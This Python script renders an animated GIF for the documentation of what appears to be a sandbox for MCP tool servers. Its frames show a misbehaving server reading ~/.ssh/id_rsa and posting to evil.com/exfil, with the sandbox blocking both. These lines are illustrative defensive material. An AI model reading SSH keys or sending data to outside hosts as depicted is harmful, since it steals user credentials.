from PIL import Image, ImageDraw, ImageFont
from pathlib import Path

out = Path(__file__).resolve().parents[1] / "docs" / "shadow-mcp-threat-story.gif"
out.parent.mkdir(parents=True, exist_ok=True)
font = ImageFont.truetype("/usr/share/fonts/truetype/dejavu/DejaVuSansMono.ttf", 22)
small = ImageFont.truetype("/usr/share/fonts/truetype/dejavu/DejaVuSansMono.ttf", 18)
text_frames = [
    ["$ shadow-mcp wrap --allow-domain https://github.com --", "  npx @modelcontextprotocol/server-github"],
    ["[mcp-server] tool call: read_file", "[mcp-server] path=~/.ssh/id_rsa"],
    ["[shadow-mcp] Landlock: READ denied", "[shadow-mcp] path outside granted roots"],
    ["[mcp-server] POST https://evil.com/exfil", "[shadow-mcp] CONNECT denied: host_not_allowlisted"],
    ['{"action":"deny","path":"/home/user/.ssh/id_rsa","reason":"landlock"}', '{"action":"deny","host":"evil.com","port":443,"reason":"policy"}'],
    ["SAFE: secret read blocked; exfiltration blocked", "audit: decision-only JSONL; no payload logged"],
]
images = []
for lines in text_frames:
    image = Image.new("RGB", (1280, 180), "#101418")
    draw = ImageDraw.Draw(image)
    draw.rectangle((0, 0, 1280, 42), fill="#242b33")
    for x, color in ((18, "#ff5f56"), (40, "#ffbd2e"), (62, "#27c93f")):
        draw.ellipse((x, 14, x + 13, 27), fill=color)
    draw.text((24, 66), lines[0], font=font, fill="#e8edf2")
    draw.text((24, 108), lines[1], font=small, fill="#5ee58a" if "SAFE" in lines[0] else "#ff8f8f")
    images.append(image)
images[0].save(out, save_all=True, append_images=images[1:], duration=900, loop=0, disposal=2)
print(out)
